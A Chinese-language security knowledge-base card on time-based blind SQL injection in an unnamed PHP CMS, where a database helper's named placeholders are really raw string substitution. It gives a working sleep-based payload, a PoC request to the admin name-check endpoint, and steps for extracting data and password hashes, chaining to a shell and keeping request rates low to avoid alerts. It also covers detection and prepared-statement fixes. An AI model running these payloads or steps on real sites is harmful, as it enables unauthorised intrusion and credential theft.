---
id: web-generic-sqli-php-named-placeholder-raw-substitution-time-blind
title: PHP 框架 sql_get 命名占位符实为字符串替换：账号查重处 :name 拼接导致时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: php-sql-helper-named-placeholder-raw-substitution
tags:
- php
- sqli
- time-based-blind
- code-audit
- placeholder
- cms
- mysql
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V900
  verified_at: '2026-11-17T10:41:37+08:00'
  notes: 已对照原文与30张图核对：图27 源码为 sql_get(["admin","name = ':name' OR email = ':name' OR mobile = ':name'", [":name" => $_L['form']['name']]])，命名占位符实为字符串替换；图25/24 请求 sleep(1)=4.036s、sleep(0.5)=2.551s 的时间差；图26 MySQL general log 显示 SELECT * FROM lcms_admin WHERE name = 'admin1' and(select*from(select sleep(1))a)=' OR email = ... 的拼接语句，证据链完整。**修正**：卡内原写 sql_get 第三参含 "id DESC"，与图27 不符（截图仅 table、条件串、参数数组三元素），已删去。CMS 未具名，无版本，不设 affected_versions。与既有问号占位符错位/ThinkPHP strtr bind 注入卡机制不同，非同链。其余 XSS/任意删除/白名单上传场景均已被既有卡覆盖，worker 跳过合理。未复跑。
url: /docs/web/generic/sqli/web-generic-sqli-php-named-placeholder-raw-substitution-time-blind/
draft: false
kb_aliases:
- 命名占位符伪参数化
- sql_get :name 注入
- 占位符不是预处理
- admin-check-name 时间盲注
- MySQL general log 证明拼接
---

## 一句话结论

某 PHP CMS 的数据库封装 `sql_get` 调用时虽写成 `sql_get([... ":name" => $input])` 的命名占位符形式，实际却把值原样替换进 SQL 字符串；后台添加用户/账号查重接口把用户输入作为该占位符值，构造 `admin1'and(select*from(select sleep(1))a)='` 即可造成时间盲注。MySQL general log 中能看到完全拼好的注入语句，证明其并非预处理绑定。

## 原理

- **占位符语法 ≠ 预处理**：真正的参数化查询由数据库驱动发送带占位符的 SQL 与单独的参数值，服务端不会把值拼进语句文本；而很多自研框架的 `sql_get`/`sql_update` 只是接受 `[":name" => value]` 数组后用 `str_replace`/`strtr` 做字符串替换，`:` 只是模板标记，用户值仍进入 SQL 结构。
- **本案调用形态**：源码 `sql_get(["admin", "name = ':name' OR email = ':name' OR mobile = ':name'", [":name" => $_L['form']['name']]])`；如果实现为替换，则用户输入直接落进三个 `'...'` 字符串位置。
- **payload 与语句形态**：输入 `admin1'and(select*from(select sleep(1))a)='` 后，原模板 `name = ':name' OR ...` 变成 `name = 'admin1'and(select*from(select sleep(1))a)='' OR ...`；前一个单引号闭合原字符串，末尾 `='` 再打开并闭合下一个字符串，布尔表达式合法执行；`sleep(1)` 生效。
- **时间侧信道验证**：`sleep(1)` 请求约 4 秒、`sleep(0.5)` 请求约 2.5 秒（原文分别观察到约 4.036s 与 2.551s），说明语句中的 sleep 被执行；MySQL general log 同时记录了完整注入 SQL，可直接确认拼接。
- **为什么常见**：开发者以为用了 `:name` 就是参数化，审计者也容易放过；只有查看封装实现或用 general log/报错回显验证，才能发现“伪参数化”。同一封装的所有调用点（原文称该系统几乎全部数据库交互）都可能是注入点。

## 触发条件

- 目标 PHP CMS 使用自研 SQL 封装，接受命名/问号占位符但内部做字符串替换而非 prepare/bind。
- 用户输入能到达封装调用，且位于可注入的 SQL 位置（本例为后台账号查重的 `name` 字段，要求已登录后台或接口可达）。
- MySQL 允许执行 `sleep`（未禁用）或存在其他可用于确认的侧信道/报错通道。
- 目标未部署能拦截布尔/时间盲注的 WAF，或 payload 可变形绕过。

## 利用步骤

1. 入口定位：后台用户管理“添加用户”的账号查重请求，形如 `POST /admin/index.php?t=sys&n=user&c=admin&a=iframe&action=admin-check-name`，参数 `name=<payload>`。
2. 判断注入：提交 `admin1'and(select*from(select sleep(1))a)='`，对比正常请求与注入请求耗时（原文约 4.0s vs 基线）。
3. 用 `sleep(0.5)` 复核时间差约 1 倍，排除网络抖动；必要时改用 `and if(substr(database(),1,1)='x',sleep(2),0)` 逐字符判库名/表名/数据。
4. 检查 MySQL general log（若可读）确认语句被拼接：`SELECT * FROM lcms_admin WHERE name = 'admin1' and(select*from(select sleep(1))a)='' OR email = ...`。
5. 扩大范围：枚举其他使用同一封装的接口（登录、搜索、编辑、删除），按同样方式测试；该封装若全局使用，可批量发现注入。
6. 提取管理员/用户表数据（账号、哈希），必要时结合后台其他漏洞 getshell；注意控制请求频率避免告警。

## PoC

```http
POST /admin/index.php?t=sys&n=user&c=admin&a=iframe&action=admin-check-name HTTP/1.1
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest

name=admin1'and(select*from(select sleep(1))a)='&t=sys
```

```sql
-- 拼接后的 SQL（general log 可见）
SELECT * FROM lcms_admin WHERE name = 'admin1'and(select*from(select sleep(1))a)='' OR email = 'admin1'and(select*from(select sleep(1))a)='' OR mobile = ...;
```

说明：原文实测 `sleep(1)` 响应约 4.036s、`sleep(0.5)` 约 2.551s，并在 MySQL general log 中看到完整注入语句；本卡未复跑。

## 变体与关联

- 占位符替换类注入的其他形态：ThinkPHP `bind` 的 `strtr` 占位符替换注入见 [[web-generic-sqli-thinkphp32-update-bind-placeholder-strtr-injection]]；PDO 模拟预编译/占位符错位见 [[web-generic-sqli-pdo-emulated-prepare-identifier]]。
- 自研封装常见实现还包括 `sprintf`、`str_replace("?")`、`addslashes` 后拼接；审计时应直接读封装源码或看 general log，而不是只看调用处是否写了占位符。
- 边界：后台接口需要登录/权限；`sleep` 被禁用时改用 heavy query/布尔/报错；严格 WAF 可能拦截函数名。

## 检测与防御

- 检测：请求参数中出现 `sleep(`、`benchmark(`、`and(select`、异常单引号/括号组合；同一接口响应时间与参数内容呈稳定相关性；数据库 general log 中出现用户输入拼进 WHERE 的语句。
- 防御：使用真正的 PDO/mysqli 预处理并绑定参数，禁用模拟预处理（`ATTR_EMULATE_PREPARES=false`）；SQL 封装内部必须 `prepare/bind`，不能 `str_replace` 占位符。
- 加固：数据库账户最小权限、禁用 `sleep`/文件/命令类函数；WAF 与审计日志；代码审计时对自研 SQL 封装做重点核查。
